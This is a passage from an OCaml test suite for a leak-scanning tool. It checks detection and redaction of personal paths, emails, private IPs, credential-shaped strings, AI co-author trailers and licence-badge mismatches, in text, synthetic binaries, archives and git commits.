open Types

let passed = ref 0
let failed = ref 0

let assert_true name cond msg =
  if cond then incr passed
  else (
    incr failed;
    Printf.eprintf "  FAIL [%s]: %s\n%!" name msg)

let has_rule id findings =
  List.exists (fun f -> String.equal f.rule_id id) findings

let write_text path content =
  let oc = open_out_bin path in
  Fun.protect
    ~finally:(fun () -> close_out_noerr oc)
    (fun () -> output_string oc content)

let write_bytes_file path b =
  let oc = open_out_bin path in
  Fun.protect
    ~finally:(fun () -> close_out_noerr oc)
    (fun () -> output_bytes oc b)

let encode_utf16le s =
  let len = String.length s in
  let b = Bytes.create (len * 2) in
  for i = 0 to len - 1 do
    Bytes.set b (i * 2) s.[i];
    Bytes.set b ((i * 2) + 1) '\x00'
  done;
  b

let build_synthetic_elf payloads =
  let buf = Buffer.create 512 in
  (* ELF64 magic header (64 bytes) *)
  Buffer.add_string buf "\x7fELF\x02\x01\x01\x00";
  Buffer.add_string buf (String.make 56 '\x00');
  List.iter
    (fun p ->
      Buffer.add_bytes buf p;
      Buffer.add_string buf "\x00\x00\x00\x00")
    payloads;
  Buffer.to_bytes buf

let build_synthetic_pe payloads =
  let buf = Buffer.create 512 in
  (* DOS header with e_lfanew = 0x40 at offset 0x3c *)
  Buffer.add_string buf "MZ";
  Buffer.add_string buf (String.make (0x3c - 2) '\x00');
  Buffer.add_string buf "\x40\x00\x00\x00";
  (* PE signature + COFF header (20 bytes) + PE32+ optional magic (0x020b) *)
  Buffer.add_string buf "PE\x00\x00";
  Buffer.add_string buf (String.make 20 '\x00');
  Buffer.add_string buf "\x0b\x02";
  Buffer.add_string buf (String.make 32 '\x00');
  List.iter
    (fun p ->
      Buffer.add_bytes buf p;
      Buffer.add_string buf "\x00\x00\x00\x00")
    payloads;
  Buffer.to_bytes buf

let test_local_paths () =
  let unix_leak = lit [ "path = \"/"; "ho"; "me/"; "alice/src\"" ] in
  let fbsd_leak = lit [ "dir = /"; "usr/"; "ho"; "me/"; "fbsddev/ports" ] in
  let mac_leak = lit [ "dir = /"; "Use"; "rs/"; "bob/dev" ] in
  let win_leak = lit [ "bin = C:"; "\\"; "Use"; "rs\\"; "carol\\app.exe" ] in
  let win_d_leak = lit [ "bin = D:"; "/"; "Use"; "rs/"; "dave/app.exe" ] in
  let placeholder = lit [ "example = /"; "ho"; "me/<user>/proj" ] in
  let fbsd_placeholder = lit [ "example = /"; "usr/"; "ho"; "me/<user>/proj" ] in
  let url_ok = lit [ "url = https://example.com/"; "ho"; "me/about" ] in
  let fbsd_url_ok = lit [ "url = https://example.com/"; "usr/"; "ho"; "me/about" ] in
  let scan s =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"test.txt" ~display_path:"test.txt" ~line_no:1 s
  in
  let f_unix = scan unix_leak in
  assert_true "path_unix" (has_rule "PATH-001" f_unix) "expected PATH-001";
  assert_true "path_unix_redacted"
    (List.for_all
       (fun f ->
         match f.snippet with
         | Some sn -> not (contains_sub ~needle:"alice" sn)
         | None -> true)
       f_unix)
    "username must be redacted";
  let f_fbsd = scan fbsd_leak in
  assert_true "path_freebsd"
    (List.length f_fbsd = 1 && has_rule "PATH-001" f_fbsd)
    "expected single PATH-001 for FreeBSD home path";
  assert_true "path_freebsd_redacted"
    (List.for_all
       (fun f ->
         match f.snippet with
         | Some sn ->
             (not (contains_sub ~needle:"fbsddev" sn))
             && sn = lit [ "/"; "usr/"; "ho"; "me/"; "<redacted>/ports" ]
         | None -> false)
       f_fbsd)
    "FreeBSD home username must be redacted cleanly";
  assert_true "path_mac" (has_rule "PATH-001" (scan mac_leak)) "expected PATH-001";
  assert_true "path_win" (has_rule "PATH-001" (scan win_leak)) "expected PATH-001";
  let f_win_d = scan win_d_leak in
  assert_true "path_win_d_drive"
    (has_rule "PATH-001" f_win_d
    && List.exists
         (fun f ->
           f.snippet = Some (lit [ "D:"; "/"; "Use"; "rs/"; "<redacted>/app.exe" ]))
         f_win_d)
    "Windows non-C drive path detected and redacted";
  assert_true "path_placeholder_ok" (scan placeholder = [])
    "placeholder path should not trigger";
  assert_true "path_fbsd_placeholder_ok" (scan fbsd_placeholder = [])
    "FreeBSD placeholder path should not trigger";
  assert_true "path_url_ok" (scan url_ok = [])
    "URL path should not trigger PATH-001";
  assert_true "path_fbsd_url_ok" (scan fbsd_url_ok = [])
    "FreeBSD URL path should not trigger PATH-001"

let test_emails () =
  let scan s =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"test.txt" ~display_path:"test.txt" ~line_no:1 s
  in
  let personal = lit [ "contact: dev"; "person@"; "myreal"; "domain.org" ] in
  let f = scan personal in
  assert_true "email_personal" (has_rule "PII-001" f) "expected PII-001";
  assert_true "email_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"myrealdomain" sn)
         | None -> true)
       f)
    "personal email must be redacted";
  assert_true "email_example_com"
    (scan "contact: info@example.com" = [])
    "example.com allowed";
  assert_true "email_example_org"
    (scan "contact: info@example.org" = [])
    "example.org allowed";
  assert_true "email_noreply_gh"
    (scan "12345+dev@users.noreply.github.com" = [])
    "GitHub noreply allowed";
  assert_true "email_git_ssh"
    (scan "git@github.com:org/repo.git" = [])
    "SSH git URL allowed";
  assert_true "email_file_ext"
    (scan "symbol@libfoo.so" = [])
    "shared library symbol allowed"

let test_ipv4 () =
  let scan s =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"net.conf" ~display_path:"net.conf" ~line_no:1 s
  in
  let priv1 = lit [ "host = 192"; ".168."; "1.42" ] in
  let priv2 = lit [ "bind = 10"; ".0."; "5.12" ] in
  let pub1 = lit [ "peer = 45"; ".33."; "32.156" ] in
  assert_true "ip_rfc1918_192" (has_rule "NET-001" (scan priv1))
    "192.168/16 flagged";
  assert_true "ip_rfc1918_10" (has_rule "NET-001" (scan priv2))
    "10/8 flagged";
  assert_true "ip_public" (has_rule "NET-001" (scan pub1))
    "non-doc public IP flagged";
  assert_true "ip_loopback" (scan "listen = 127.0.0.1" = []) "127.0.0.1 allowed";
  assert_true "ip_any" (scan "listen = 0.0.0.0" = []) "0.0.0.0 allowed";
  assert_true "ip_rfc5737_a" (scan "doc = 192.0.2.10" = []) "192.0.2.x allowed";
  assert_true "ip_rfc5737_b" (scan "doc = 198.51.100.42" = [])
    "198.51.100.x allowed";
  assert_true "ip_rfc5737_c" (scan "doc = 203.0.113.7" = [])
    "203.0.113.x allowed";
  assert_true "ip_oid_ok" (scan "oid = 1.2.840.113549.1" = [])
    "5-part OID not treated as IPv4";
  assert_true "ip_ver_ok" (scan "version 1.0.0.0" = [])
    "version quad allowed"

let test_secrets_and_redaction () =
  let scan s =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"cfg.txt" ~display_path:"cfg.txt" ~line_no:1 s
  in
  let raw_gh = lit [ "gh"; "p_"; "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789" ] in
  let raw_aws = lit [ "AK"; "IA"; "1234567890ABCDEF" ] in
  let raw_pem = lit [ "-----BE"; "GIN RSA "; "PRIV"; "ATE KEY-----" ] in
  let raw_assign =
    lit [ "api"; "_key = \"superSecretValue987654321\"" ]
  in
  let raw_url =
    lit [ "https://"; "admin"; ":"; "s3cr3t"; "P4ss"; "@"; "db.internal.invalid/app" ]
  in
  let f_gh = scan ("token = " ^ raw_gh) in
  assert_true "sec_gh" (has_rule "SEC-002" f_gh) "GitHub token detected";
  assert_true "sec_gh_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:raw_gh sn)
         | None -> true)
       f_gh)
    "GitHub token must be redacted";
  let f_aws = scan ("key = " ^ raw_aws) in
  assert_true "sec_aws" (has_rule "SEC-003" f_aws) "AWS key detected";
  assert_true "sec_pem" (has_rule "SEC-001" (scan raw_pem)) "PEM header detected";
  assert_true "sec_assign" (has_rule "SEC-005" (scan raw_assign))
    "hardcoded credential detected";
  assert_true "sec_url" (has_rule "SEC-006" (scan raw_url))
    "URL credential detected";
  assert_true "sec_placeholder_ok"
    (scan (lit [ "api"; "_key = \"YOUR_API_KEY_PLACEHOLDER\"" ]) = [])
    "placeholder credential allowed"

let test_ai_and_sdk_and_paths () =
  let scan s =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"code.c" ~display_path:"code.c" ~line_no:1 s
  in
  let trailer =
    lit [ "Co-Auth"; "ored-By: "; "Cla"; "ude <noreply@example.com>" ]
  in
  let gen_note = lit [ "// Genera"; "ted by Gem"; "ini" ] in
  let sdk_cfg =
    {
      Config.default with
      sdk_files = [ "libvendor_sdk"; "vendor_api.h" ];
      sdk_markers = [ "vendor_sdk_init"; "libvendor_sdk" ];
    }
  in
  let sdk_ref = "dlopen(\"libvendor_sdk.so\")" in
  assert_true "ai_trailer" (has_rule "AI-001" (scan trailer))
    "AI Co-Authored-By detected";
  assert_true "ai_gen" (has_rule "AI-001" (scan gen_note))
    "AI generated-by marker detected";
  assert_true "sdk_default_clean" (scan sdk_ref = [])
    "unconfigured global policy has no hardcoded SDK marker";
  assert_true "sdk_ref"
    (has_rule "SDK-002"
       (Rules.scan_line ~config:sdk_cfg ~policy:Global
          ~ignores:Policy.empty_ignore ~rel_path:"code.c"
          ~display_path:"code.c" ~line_no:1 sdk_ref))
    "configured SDK marker detected";
  let f_agent =
    Rules.check_path ~policy:Global
      ~rel_path:(lit [ "GEM"; "INI.md" ])
      ~display_path:(lit [ "GEM"; "INI.md" ])
      ()
  in
  assert_true "agent_file" (has_rule "AGENT-001" f_agent)
    "forbidden agent file detected";
  let f_env_ex =
    Rules.check_path ~policy:Global ~rel_path:".env.example"
      ~display_path:".env.example" ()
  in
  assert_true "env_example_ok" (f_env_ex = []) ".env.example allowed";
  let f_sdk_file =
    Rules.check_path ~config:sdk_cfg ~policy:Global
      ~rel_path:"libvendor_sdk.so" ~display_path:"libvendor_sdk.so" ()
  in
  assert_true "sdk_file" (has_rule "SDK-001" f_sdk_file)
    "configured proprietary SDK filename detected"

let test_ignore_and_inline () =
  let ignores =
    Policy.parse_ignore_lines
      [
        "# comment";
        "vendor/**";
        "NET-001:docs/*.md";
      ]
  in
  assert_true "ignore_vendor"
    (Policy.is_path_ignored ignores "vendor/sub/a.c")
    "vendor/** should ignore nested files";
  assert_true "ignore_rule_scoped"
    (Policy.is_rule_ignored ignores ~rule_id:"NET-001" "docs/net.md")
    "rule-scoped ignore should match NET-001";
  assert_true "ignore_rule_scoped_other"
    (not (Policy.is_rule_ignored ignores ~rule_id:"PATH-001" "docs/net.md"))
    "rule-scoped ignore should not suppress PATH-001";
  let line_ip = lit [ "ip = 192"; ".168."; "1.5 // airlock:ignore[NET-001]" ] in
  let fs =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"a.c" ~display_path:"a.c" ~line_no:1 line_ip
  in
  assert_true "inline_ignore_specific" (fs = [])
    "inline airlock:ignore[NET-001] suppresses NET-001"

let test_policy_packs () =
  let poly_line = lit [ "license = \"Poly"; "Form-Strict-1.0.0\"" ] in
  let f_glob =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"Cargo.toml" ~display_path:"Cargo.toml" ~line_no:1 poly_line
  in
  let f_perm =
    Rules.scan_line ~policy:Permissive ~ignores:Policy.empty_ignore
      ~rel_path:"Cargo.toml" ~display_path:"Cargo.toml" ~line_no:1 poly_line
  in
  assert_true "policy_global_allows_poly" (f_glob = [])
    "global policy allows PolyForm in manifest";
  assert_true "policy_permissive_blocks_poly" (has_rule "LIC-PERM-001" f_perm)
    "permissive policy flags PolyForm in manifest";
  let clean_cfg =
    {
      Config.default with
      cleanroom_headers = [ "#include <legacy/debug.h>" ];
      cleanroom_markers = [ "proprietary_runtime_v1" ];
    }
  in
  let legacy_line = "#include <legacy/debug.h>" in
  let f_w_glob =
    Rules.scan_line ~config:clean_cfg ~policy:Global
      ~ignores:Policy.empty_ignore ~rel_path:"loader.c" ~display_path:"loader.c"
      ~line_no:1 legacy_line
  in
  let f_w_clean =
    Rules.scan_line ~config:clean_cfg ~policy:Cleanroom
      ~ignores:Policy.empty_ignore ~rel_path:"loader.c" ~display_path:"loader.c"
      ~line_no:1 legacy_line
  in
  let f_m_clean =
    Rules.scan_line ~config:clean_cfg ~policy:Cleanroom
      ~ignores:Policy.empty_ignore ~rel_path:"loader.c" ~display_path:"loader.c"
      ~line_no:1 "call proprietary_runtime_v1()"
  in
  assert_true "policy_global_ignores_cleanroom_rule" (f_w_glob = [])
    "global policy does not run cleanroom-only rule";
  assert_true "policy_cleanroom_blocks_header" (has_rule "CLEAN-001" f_w_clean)
    "cleanroom policy flags configured legacy header";
  assert_true "policy_cleanroom_blocks_marker" (has_rule "CLEAN-002" f_m_clean)
    "cleanroom policy flags configured runtime marker"

let test_synthetic_elf_and_pe () =
  let elf_path = lit [ "/"; "ho"; "me/"; "buildbot/src/main.c" ] in
  let elf_aws = lit [ "AK"; "IA"; "9988776655AABBCC" ] in
  let elf_bytes =
    build_synthetic_elf
      [ Bytes.of_string elf_path; Bytes.of_string elf_aws ]
  in
  assert_true "detect_elf64"
    (Artifact.detect_kind ~path:"tool" elf_bytes = Artifact.Elf "ELF64")
    "detect ELF64 magic";
  let elf_out =
    Artifact.scan_bytes ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"tool" ~display_path:"tool" elf_bytes
  in
  assert_true "elf_path_leak" (has_rule "PATH-001" elf_out.findings)
    "ELF ASCII path leak detected";
  assert_true "elf_aws_leak" (has_rule "SEC-003" elf_out.findings)
    "ELF ASCII secret leak detected";
  assert_true "elf_bin_count" (elf_out.binaries_scanned = 1)
    "binaries_scanned = 1";
  let clean_elf =
    build_synthetic_elf [ Bytes.of_string "airlock clean binary payload" ]
  in
  let clean_out =
    Artifact.scan_bytes ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"clean" ~display_path:"clean" clean_elf
  in
  assert_true "elf_clean" (clean_out.findings = []) "clean ELF has 0 findings";
  (* Synthetic PE32+ with UTF-16LE Windows path & UTF-16LE proprietary SDK *)
  let win_wide =
    encode_utf16le (lit [ "C:"; "\\"; "Use"; "rs\\"; "builder\\out.pdb" ])
  in
  let sdk_cfg =
    { Config.default with sdk_markers = [ "libvendor_sdk.dll" ] }
  in
  let sdk_wide = encode_utf16le "libvendor_sdk.dll" in
  (* Put a 1-byte pad before sdk_wide to test odd-offset UTF-16LE alignment *)
  let odd_sdk = Bytes.cat (Bytes.of_string "\x01") sdk_wide in
  let pe_bytes = build_synthetic_pe [ win_wide; odd_sdk ] in
  assert_true "detect_pe32plus"
    (Artifact.detect_kind ~path:"app.exe" pe_bytes = Artifact.Pe "PE32+")
    "detect PE32+ magic";
  let pe_out =
    Artifact.scan_bytes ~config:sdk_cfg ~policy:Global
      ~ignores:Policy.empty_ignore ~rel_path:"app.exe" ~display_path:"app.exe"
      pe_bytes
  in
  assert_true "pe_utf16le_path" (has_rule "PATH-001" pe_out.findings)
    "PE UTF-16LE path leak detected";
  assert_true "pe_utf16le_sdk" (has_rule "SDK-002" pe_out.findings)
    "PE odd-aligned UTF-16LE SDK leak detected";
  assert_true "pe_utf16le_member_tag"
    (List.exists
       (fun f ->
         match f.location.member with
         | Some m -> contains_sub ~needle:"utf16le" m
         | None -> false)
       pe_out.findings)
    "PE finding member tag mentions utf16le"

let test_archives_targz_and_zip () =
  let tmp = Artifact.make_temp_dir () in
  Fun.protect
    ~finally:(fun () -> Artifact.rm_rf tmp)
    (fun () ->
      let stage = Filename.concat tmp "pkg" in
      Unix.mkdir stage 0o700;
      write_text (Filename.concat stage "ok.txt") "all clean here\n";
      write_text
        (Filename.concat stage "notes.txt")
        (lit [ "built at /"; "ho"; "me/"; "devuser/src\n" ]);
      let elf =
        build_synthetic_elf
          [ Bytes.of_string (lit [ "gh"; "p_"; "ZzYyXxWwVvUuTtSsRrQqPpOoNnMm123456" ]) ]
      in
      write_bytes_file (Filename.concat stage "helper.bin") elf;
      let tgz = Filename.concat tmp "release.tar.gz" in
      (match Artifact.find_in_path "tar" with
      | Some tar -> (
          match
            Artifact.run_cmd tar [| tar; "-czf"; tgz; "-C"; tmp; "pkg" |]
          with
          | Ok (0, _, _) ->
              let out =
                Artifact.scan_file ~policy:Global ~ignores:Policy.empty_ignore
                  ~rel_path:"release.tar.gz" ~display_path:tgz tgz
              in
              assert_true "targz_text_leak" (has_rule "PATH-001" out.findings)
                "tar.gz text member path leak detected";
              assert_true "targz_bin_leak" (has_rule "SEC-002" out.findings)
                "tar.gz binary member token leak detected";
              assert_true "targz_counts"
                (out.archives_scanned >= 1 && out.binaries_scanned >= 1)
                "tar.gz stats record archive and binary"
          | _ -> assert_true "targz_create" false "failed to create tar.gz")
      | None -> assert_true "tar_present" false "tar not found");
      (* Zip test with PE UTF-16LE leak *)
      let pe_path = Filename.concat stage "win.dll" in
      let pe =
        build_synthetic_pe
          [
            encode_utf16le
              (lit [ "C:"; "\\"; "Use"; "rs\\"; "ci\\build\\win.pdb" ]);
          ]
      in
      write_bytes_file pe_path pe;
      let zip_path = Filename.concat tmp "win-release.zip" in
      let py_opt =
        match Platform.find_in_path "python3" with
        | Some _ as p -> p
        | None -> Platform.find_in_path "python"
      in
      match py_opt with
      | Some py -> (
          let code =
            "import sys, zipfile; z = zipfile.ZipFile(sys.argv[1], 'w'); z.write(sys.argv[2], 'bin/win.dll'); z.close()"
          in
          match Artifact.run_cmd py [| py; "-c"; code; zip_path; pe_path |] with
          | Ok (0, _, _) ->
              let zout =
                Artifact.scan_file ~policy:Global ~ignores:Policy.empty_ignore
                  ~rel_path:"win-release.zip" ~display_path:zip_path zip_path
              in
              assert_true "zip_pe_utf16le" (has_rule "PATH-001" zout.findings)
                "zip PE UTF-16LE path leak detected"
          | _ -> assert_true "zip_create" false "failed to create test zip")
      | None -> ())

let test_license_audit () =
  let tmp = Artifact.make_temp_dir () in
  Fun.protect
    ~finally:(fun () -> Artifact.rm_rf tmp)
    (fun () ->
      (* Case 1: Matching PolyForm Strict + Markdown badge *)
      let r1 = Filename.concat tmp "r1" in
      Unix.mkdir r1 0o700;
      write_text (Filename.concat r1 "LICENSE")
        "# PolyForm Strict License 1.0.0\nhttps://polyformproject.org/licenses/strict/1.0.0\n";
      write_text (Filename.concat r1 "README.md")
        "# r1\n[![License: PolyForm Strict 1.0.0](https://img.shields.io/badge/License-PolyForm--Strict--1.0.0-red.svg)](LICENSE)\n";
      let rep1 = License.audit_repo ~policy:Global r1 in
      assert_true "lic_poly_match" (rep1.findings = [])
        "PolyForm Strict badge matches LICENSE";
      let rep1_perm = License.audit_repo ~policy:Permissive r1 in
      assert_true "lic_poly_permissive_err"
        (has_rule "LIC-004" rep1_perm.findings)
        "PolyForm rejected under permissive policy";
      (* Case 2: Matching BSD-3-Clause + HTML img badge *)
      let r2 = Filename.concat tmp "r2" in
      Unix.mkdir r2 0o700;
      write_text (Filename.concat r2 "LICENSE")
        "BSD 3-Clause License\nRedistribution and use in source and binary forms...\nNeither the name of the copyright holder...\n";
      write_text (Filename.concat r2 "README.md")
        "<a href=\"LICENSE\"><img src=\"https://img.shields.io/badge/License-BSD_3--Clause-blue.svg\" alt=\"License: BSD-3-Clause\" /></a>\n";
      let rep2 = License.audit_repo ~policy:Permissive r2 in
      assert_true "lic_bsd3_html_match" (rep2.findings = [])
        "BSD-3-Clause HTML badge matches and passes permissive policy";
      (* Case 3: Mismatched MIT vs Apache-2.0 badge *)
      let r3 = Filename.concat tmp "r3" in
      Unix.mkdir r3 0o700;
      write_text (Filename.concat r3 "LICENSE")
        "MIT License\nPermission is hereby granted, free of charge, to any person obtaining a copy without restriction...\n";
      write_text (Filename.concat r3 "README.md")
        "[![License: Apache-2.0](https://img.shields.io/badge/License-Apache_2.0-blue.svg)](LICENSE)\n";
      let rep3 = License.audit_repo ~policy:Global r3 in
      assert_true "lic_mismatch" (has_rule "LIC-003" rep3.findings)
        "mismatched badge triggers LIC-003";
      (* Case 4: Missing badge *)
      let r4 = Filename.concat tmp "r4" in
      Unix.mkdir r4 0o700;
      write_text (Filename.concat r4 "LICENSE")
        "MIT License\nPermission is hereby granted, free of charge, to any person obtaining a copy without restriction...\n";
      write_text (Filename.concat r4 "README.md") "# No badge here\n";
      let rep4 = License.audit_repo ~policy:Global r4 in
      assert_true "lic_missing_badge" (has_rule "LIC-002" rep4.findings)
        "missing badge triggers LIC-002";
      (* Case 5: Matching MIT-CMU license + yellow shields.io badge *)
      let r5 = Filename.concat tmp "r5" in
      Unix.mkdir r5 0o700;
      write_text (Filename.concat r5 "LICENSE")
        "Copyright (c) 2026 Example Org\n\nPermission to use, copy, modify, and distribute this software and its documentation for any purpose and without fee is hereby granted, provided that the above copyright notice appear in all copies and that both that copyright notice and this permission notice appear in supporting documentation, and that the name of Example Org not be used in advertising or publicity pertaining to distribution of the software without specific, written prior permission.\n";
      write_text (Filename.concat r5 "README.md")
        "# r5\n[![License: MIT-CMU](https://img.shields.io/badge/License-MIT--CMU-yellow.svg)](LICENSE)\n";
      let rep5 = License.audit_repo ~policy:Permissive r5 in
      assert_true "lic_mit_cmu_match"
        (rep5.detected_license = Some Mit_cmu && rep5.findings = [])
        "MIT-CMU license and badge match and pass permissive policy";
      (* Case 6: MITNC-1.0 with black badge passes Global, blocked by Permissive *)
      let r6 = Filename.concat tmp "r6" in
      Unix.mkdir r6 0o700;
      write_text (Filename.concat r6 "LICENSE")
        "MIT + NO CLAUDE License (MITNC-1.0)\nSPDX-License-Identifier: LicenseRef-MITNC-1.0\n\nPermission is hereby granted, free of charge, to any person obtaining a copy without restriction...\n";
      write_text (Filename.concat r6 "README.md")
        "# r6\n[![License: MITNC-1.0](https://img.shields.io/badge/License-MITNC--1.0-black.svg)](LICENSE)\n";
      let rep6 = License.audit_repo ~policy:Global r6 in
      assert_true "lic_mitnc10_black_match"
        (rep6.detected_license = Some Mitnc_1_0 && rep6.findings = [])
        "MITNC-1.0 black badge matches LICENSE under global policy";
      let rep6_perm = License.audit_repo ~policy:Permissive r6 in
      assert_true "lic_mitnc10_permissive_err"
        (has_rule "LIC-004" rep6_perm.findings)
        "MITNC-1.0 rejected under permissive policy";
      (* Case 7: MITNC-1.1 with black badge passes Global, non-black badge triggers LIC-003 *)
      let r7 = Filename.concat tmp "r7" in
      Unix.mkdir r7 0o700;
      write_text (Filename.concat r7 "LICENSE")
        "MIT + No Capture License (MITNC-1.1)\nSPDX-License-Identifier: LicenseRef-MITNC-1.1\n\nPermission is hereby granted, free of charge, to any person obtaining a copy without restriction...\n";
      write_text (Filename.concat r7 "README.md")
        "# r7\n[![License: MITNC-1.1](https://img.shields.io/badge/License-MITNC--1.1-black.svg)](LICENSE)\n";
      let rep7 = License.audit_repo ~policy:Global r7 in
      assert_true "lic_mitnc11_black_match"
        (rep7.detected_license = Some Mitnc_1_1 && rep7.findings = [])
        "MITNC-1.1 black badge matches LICENSE under global policy";
      let rep7_perm = License.audit_repo ~policy:Permissive r7 in
      assert_true "lic_mitnc11_permissive_err"
        (has_rule "LIC-004" rep7_perm.findings)
        "MITNC-1.1 rejected under permissive policy";
      let r8 = Filename.concat tmp "r8" in
      Unix.mkdir r8 0o700;
      write_text (Filename.concat r8 "LICENSE")
        "MIT + No Capture License (MITNC-1.1)\nSPDX-License-Identifier: LicenseRef-MITNC-1.1\n";
      write_text (Filename.concat r8 "README.md")
        "# r8\n[![License: MITNC-1.1](https://img.shields.io/badge/License-MITNC--1.1-blueviolet.svg)](LICENSE)\n";
      let rep8 = License.audit_repo ~policy:Global r8 in
      assert_true "lic_mitnc11_non_black_err"
        (has_rule "LIC-003" rep8.findings)
        "MITNC-1.1 non-black badge triggers LIC-003";
      let r9 = Filename.concat tmp "r9" in
      Unix.mkdir r9 0o700;
      write_text (Filename.concat r9 "LICENSE")
        "MIT + No Capture License (MITNC-1.1)\nSPDX-License-Identifier: LicenseRef-MITNC-1.1\n";
      write_text (Filename.concat r9 "README.md")
        "# r9\n[![License: MITNC-1.0](https://img.shields.io/badge/License-MITNC--1.0-black.svg)](LICENSE)\n";
      let rep9 = License.audit_repo ~policy:Global r9 in
      assert_true "lic_mitnc_ver_mismatch"
        (has_rule "LIC-003" rep9.findings)
        "MITNC-1.0 badge against MITNC-1.1 LICENSE triggers LIC-003")

let test_git_staged_and_hooks () =
  match Artifact.find_in_path "git" with
  | None -> assert_true "git_present" false "git not found"
  | Some git ->
      let tmp = Artifact.make_temp_dir () in
      Fun.protect
        ~finally:(fun () -> Artifact.rm_rf tmp)
        (fun () ->
          let run args =
            Artifact.run_cmd git (Array.of_list (git :: "-C" :: tmp :: args))
          in
          ignore (run [ "init"; "-q" ]);
          ignore (run [ "config"; "user.name"; "Test Dev" ]);
          ignore
            (run
               [
                 "config";
                 "user.email";
                 lit [ "dev"; "@personal"; "host.org" ];
               ]);
          write_text (Filename.concat tmp "clean.txt") "hello world\n";
          ignore (run [ "add"; "clean.txt" ]);
          (match Git.git_staged_scan ~policy:Global tmp with
          | Ok res ->
              assert_true "git_personal_email_warn"
                (has_rule "GIT-001" res.findings)
                "personal git user.email triggers GIT-001"
          | Error e -> assert_true "git_staged_run1" false e);
          (* Switch to noreply email and stage leaking diff *)
          ignore
            (run [ "config"; "user.email"; "123+dev@users.noreply.github.com" ]);
          let leak_content =
            "line1 ok\n"
            ^ lit [ "dir = /"; "ho"; "me/"; "someone/code\n" ]
            ^ lit [ "key = AK"; "IA"; "AABBCCDDEEFF1122\n" ]
          in
          write_text (Filename.concat tmp "leak.txt") leak_content;
          ignore (run [ "add"; "leak.txt" ]);
          (match Git.git_staged_scan ~policy:Global tmp with
          | Ok res ->
              assert_true "git_staged_no_email_warn"
                (not (has_rule "GIT-001" res.findings))
                "noreply email clears GIT-001";
              assert_true "git_staged_path_leak"
                (has_rule "PATH-001" res.findings)
                "staged diff catches PATH-001";
              assert_true "git_staged_aws_leak"
                (has_rule "SEC-003" res.findings)
                "staged diff catches SEC-003";
              assert_true "git_staged_line_no"
                (List.exists
                   (fun f ->
                     f.rule_id = "PATH-001" && f.location.line = Some 2)
                   res.findings)
                "staged diff reports exact line number 2"
          | Error e -> assert_true "git_staged_run2" false e);
          (* Commit message checks *)
          let msg_ok = Filename.concat tmp "msg_ok.txt" in
          write_text msg_ok "Add scanner module\n\n# git comment line\n";
          (match Git.check_commit_msg ~policy:Global msg_ok with
          | Ok res ->
              assert_true "commit_msg_clean" (res.findings = [])
                "clean commit message passes"
          | Error e -> assert_true "commit_msg_clean_run" false e);
          let msg_bad = Filename.concat tmp "msg_bad.txt" in
          write_text msg_bad
            ("Update build\n\n"
            ^ lit [ "Co-Auth"; "ored-By: "; "Gem"; "ini <noreply@example.com>\n" ]);
          (match Git.check_commit_msg ~policy:Global msg_bad with
          | Ok res ->
              assert_true "commit_msg_ai_blocked"
                (has_rule "AI-001" res.findings)
                "AI trailer in commit message blocked"
          | Error e -> assert_true "commit_msg_bad_run" false e);
          let msg_empty = Filename.concat tmp "msg_empty.txt" in
          write_text msg_empty "# only comments\n\n";
          (match Git.check_commit_msg ~policy:Global msg_empty with
          | Ok res ->
              assert_true "commit_msg_empty" (has_rule "GIT-003" res.findings)
                "empty commit message triggers GIT-003"
          | Error e -> assert_true "commit_msg_empty_run" false e);
          (* Hook installation *)
          match Git.install_hooks tmp with
          | Ok _ ->
              let pre = Filename.concat tmp ".git/hooks/pre-commit" in
              let cm = Filename.concat tmp ".git/hooks/commit-msg" in
              assert_true "hook_pre_exists" (Sys.file_exists pre)
                "pre-commit hook installed";
              assert_true "hook_cm_exists" (Sys.file_exists cm)
                "commit-msg hook installed";
              let st = Unix.stat pre in
              assert_true "hook_exec"
                (Platform.is_windows || st.Unix.st_perm land 0o111 <> 0)
                "hook is executable"
          | Error e -> assert_true "install_hooks" false e)

let test_domain_parallel_and_render () =
  let tmp = Artifact.make_temp_dir () in
  Fun.protect
    ~finally:(fun () -> Artifact.rm_rf tmp)
    (fun () ->
      for i = 1 to 30 do
        let p = Filename.concat tmp (Printf.sprintf "clean_%02d.txt" i) in
        write_text p (Printf.sprintf "clean file %d with doc ip 192.0.2.%d\n" i i)
      done;
      write_text (Filename.concat tmp "bad_1.txt")
        (lit [ "p = /"; "ho"; "me/"; "u1/a\n" ]);
      write_text (Filename.concat tmp "bad_2.txt")
        (lit [ "k = AK"; "IA"; "1122334455667788\n" ]);
      write_text (Filename.concat tmp "bad_3.txt")
        (lit [ "e = test"; "user@"; "private"; "mail.net\n" ]);
      let cfg =
        { Config.default with forbidden_terms = [ "internal_codename_x" ] }
      in
      write_text (Filename.concat tmp "bad_4.txt") "s = internal_codename_x\n";
      write_text (Filename.concat tmp "bad_5.txt")
        (lit [ "ip = 192"; ".168."; "10.20\n" ]);
      write_text (Filename.concat tmp "bad_6.txt")
        (lit [ "-----BE"; "GIN EC "; "PRIV"; "ATE KEY-----\n" ]);
      match
        ( Scanner.scan_paths ~config:cfg ~policy:Global ~jobs:1 [ tmp ],
          Scanner.scan_paths ~config:cfg ~policy:Global ~jobs:4 [ tmp ] )
      with
      | Ok r1, Ok r4 ->
          assert_true "parallel_domains_used" (r4.stats.domains_used = 4)
            "4 domains used for 36 files";
          assert_true "parallel_count" (List.length r4.findings = 6)
            "found all 6 leaks";
          assert_true "parallel_deterministic" (r1.findings = r4.findings)
            "1-domain and 4-domain results are identical";
          let json_out = Render.render_scan ~format:Json r4 in
          let sarif_out = Render.render_scan ~format:Sarif r4 in
          let text_out = Render.render_scan ~format:Text r4 in
          assert_true "render_json_valid_fields"
            (contains_sub ~needle:"\"tool\": \"airlock\"" json_out
